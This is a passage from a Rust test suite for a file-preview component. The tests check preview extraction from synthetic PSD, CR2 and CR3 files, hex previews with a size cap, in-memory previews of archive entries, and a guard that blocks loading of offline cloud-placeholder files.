    assert_eq!(probe_image_dimensions_bytes(&webp), Some((800, 600)));

    // 3. Synthetic PSD with Image Resource Block 0x040C (1036) thumbnail JPEG.
    let thumb_jpg = build_minimal_jpeg(320, 200);
    let mut psd = Vec::new();
    psd.extend_from_slice(b"8BPS");
    psd.extend_from_slice(&1u16.to_be_bytes());
    psd.extend_from_slice(&[0u8; 6]);
    psd.extend_from_slice(&3u16.to_be_bytes()); // channels
    psd.extend_from_slice(&1080u32.to_be_bytes()); // height
    psd.extend_from_slice(&1920u32.to_be_bytes()); // width
    psd.extend_from_slice(&8u16.to_be_bytes()); // depth
    psd.extend_from_slice(&3u16.to_be_bytes()); // RGB
    psd.extend_from_slice(&0u32.to_be_bytes()); // color mode len = 0

    let mut res_block = Vec::new();
    res_block.extend_from_slice(b"8BIM");
    res_block.extend_from_slice(&0x040Cu16.to_be_bytes());
    res_block.extend_from_slice(&[0u8, 0u8]); // empty pascal name padded to 2 bytes
    let res_payload_len = (28 + thumb_jpg.len()) as u32;
    res_block.extend_from_slice(&res_payload_len.to_be_bytes());
    res_block.extend_from_slice(&[0u8; 28]); // 28-byte PSD thumbnail header
    res_block.extend_from_slice(&thumb_jpg);
    if res_block.len() % 2 == 1 {
        res_block.push(0);
    }
    psd.extend_from_slice(&(res_block.len() as u32).to_be_bytes());
    psd.extend_from_slice(&res_block);

    let (psd_jpg, psd_meta) =
        extract_raw_or_design_preview_bytes("psd", &psd).expect("extract PSD thumb");
    assert_eq!(psd_jpg, thumb_jpg);
    let psd_meta = psd_meta.expect("PSD canvas meta");
    assert_eq!((psd_meta.width, psd_meta.height), (1920, 1080));

    // 4. Synthetic CR2/DNG TIFF RAW with IFD JPEG preview + EXIF tags.
    let raw_jpg = build_minimal_jpeg(1600, 1200);
    let raw_tiff = build_synthetic_tiff_exif(Some(&raw_jpg));
    let (extracted_raw_jpg, raw_exif) =
        extract_raw_or_design_preview_bytes("cr2", &raw_tiff).expect("extract CR2 preview");
    assert_eq!(extracted_raw_jpg, raw_jpg);
    let raw_exif = raw_exif.expect("CR2 EXIF");
    assert_eq!(raw_exif.camera_model.as_deref(), Some("EOS R5"));
    assert_eq!((raw_exif.width, raw_exif.height), (1600, 1200));

    // 5. Synthetic CR3 PRVW box.
    let mut cr3 = Vec::new();
    let ftyp = b"\x00\x00\x00\x10ftypcrx \x00\x00\x00\x00";
    cr3.extend_from_slice(ftyp);
    let prvw_len = (8 + 16 + thumb_jpg.len()) as u32;
    cr3.extend_from_slice(&prvw_len.to_be_bytes());
    cr3.extend_from_slice(b"PRVW");
    cr3.extend_from_slice(&[0u8; 16]);
    cr3.extend_from_slice(&thumb_jpg);
    let (cr3_jpg, _) = extract_raw_or_design_preview_bytes("cr3", &cr3).expect("extract CR3 PRVW");
    assert_eq!(cr3_jpg, thumb_jpg);
}

#[test]
fn hex_64kib_cap_and_zero_disk_archive_entry_multiformat_preview() {
    let tmp = TempDir::new("hex-and-dispatch");

    // 1. Hex 64 KiB cap & offset seek.
    let big_bin: Vec<u8> = (0..(MAX_HEX_PREVIEW_BYTES + 1024))
        .map(|i| (i & 0xFF) as u8)
        .collect();
    let hex = format_hex_bytes(&big_bin, 0, big_bin.len() as u64);
    assert!(hex.truncated);
    assert_eq!(hex.lines.len(), MAX_HEX_PREVIEW_BYTES / 16);
    assert_eq!(hex.lines[0].offset, 0);
    assert!(hex.lines[0].hex_bytes.starts_with("00 01 02 03"));

    let bin_path = tmp.path().join("firmware.bin");
    fs::write(&bin_path, b"0123456789ABCDEFHello\x00World\xFF").unwrap();
    let slice_hex = load_hex_preview(&bin_path, 16, 16).unwrap();
    assert!(!slice_hex.truncated);
    assert_eq!(slice_hex.lines.len(), 1);
    assert_eq!(slice_hex.lines[0].offset, 16);
    assert_eq!(slice_hex.lines[0].ascii, "Hello.World.");

    // `load_preview_with_options(path, true)` forces Hex on any file, while `false` highlights `.rs`.
    let rs_path = tmp.path().join("mod_demo.rs");
    fs::write(&rs_path, b"pub fn main() { println!(\"ok\"); }\n").unwrap();
    assert!(matches!(
        load_preview_with_options(&rs_path, true).unwrap(),
        PreviewContent::Hex(_)
    ));
    assert!(matches!(
        load_preview_with_options(&rs_path, false).unwrap(),
        PreviewContent::HighlightedText { ref language_hint, .. } if language_hint == "rust"
    ));

    // 2. Zero-disk-write archive entry preview across all new formats.
    assert!(matches!(
        preview_entry_bytes("README.md", b"# Hello\n\nBody"),
        PreviewContent::Markdown { .. }
    ));
    assert!(matches!(
        preview_entry_bytes("icon.svg", b"<svg viewBox='0 0 32 32'><circle r='4'/></svg>"),
        PreviewContent::Svg(_)
    ));
    assert!(matches!(
        preview_entry_bytes("doc.pdf", &build_minimal_pdf(1)),
        PreviewContent::Pdf { total_pages: 1, first_page: Some(_), .. }
    ));
    let docx_bytes = build_zip_bytes(&[(
        "word/document.xml",
        br#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>In-memory DOCX</w:t></w:r></w:p></w:body></w:document>"#,
    )]);
    assert!(matches!(
        preview_entry_bytes("memo.docx", &docx_bytes),
        PreviewContent::Office { ref extension, .. } if extension == "docx"
    ));
    assert!(matches!(
        preview_entry_bytes_with_options("main.rs", b"fn run() {}", false),
        PreviewContent::HighlightedText { ref language_hint, .. } if language_hint == "rust"
    ));
    assert!(matches!(
        preview_entry_bytes_with_options("blob.bin", &[0x00, 0xDE, 0xAD, 0xBE, 0xEF], false),
        PreviewContent::Hex(_)
    ));
}

#[test]
fn online_only_cloud_placeholder_guard_blocks_all_new_preview_loaders() {
    let tmp = TempDir::new("online-only-guard");
    let offline_file = tmp.path().join("cloud_placeholder.pdf");
    fs::write(&offline_file, b"%PDF-1.4\n").unwrap();

    let wide: Vec<u16> = offline_file
        .as_os_str()
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();
    // SAFETY: `wide` is a valid NUL-terminated UTF-16 path.
    unsafe { SetFileAttributesW(PCWSTR(wide.as_ptr()), FILE_ATTRIBUTE_OFFLINE) }
        .expect("set FILE_ATTRIBUTE_OFFLINE");

    assert_eq!(load_text_chunk(&offline_file, 0, 10).unwrap_err().kind(), ErrorKind::WouldBlock);
    assert_eq!(
        load_office_preview(&offline_file, "docx").unwrap_err().kind(),
        ErrorKind::WouldBlock
    );
    assert_eq!(load_and_sanitize_svg(&offline_file).unwrap_err().kind(), ErrorKind::WouldBlock);
    assert_eq!(load_hex_preview(&offline_file, 0, 64).unwrap_err().kind(), ErrorKind::WouldBlock);
    assert_eq!(
        load_raw_or_design_preview(&offline_file, "cr2").unwrap_err().kind(),
        ErrorKind::WouldBlock
    );
    assert_eq!(
        render_pdf_page_cached(&offline_file, 0, 400).unwrap_err().kind(),
        ErrorKind::WouldBlock
    );
    assert!(parse_exif_meta_from_path(&offline_file).is_none());
    assert!(matches!(
        load_preview_with_options(&offline_file, true).unwrap(),
        PreviewContent::Unsupported { .. }
    ));

    // SAFETY: Restore normal attribute before TempDir drops.
    let _ = unsafe { SetFileAttributesW(PCWSTR(wide.as_ptr()), FILE_ATTRIBUTE_NORMAL) };
}
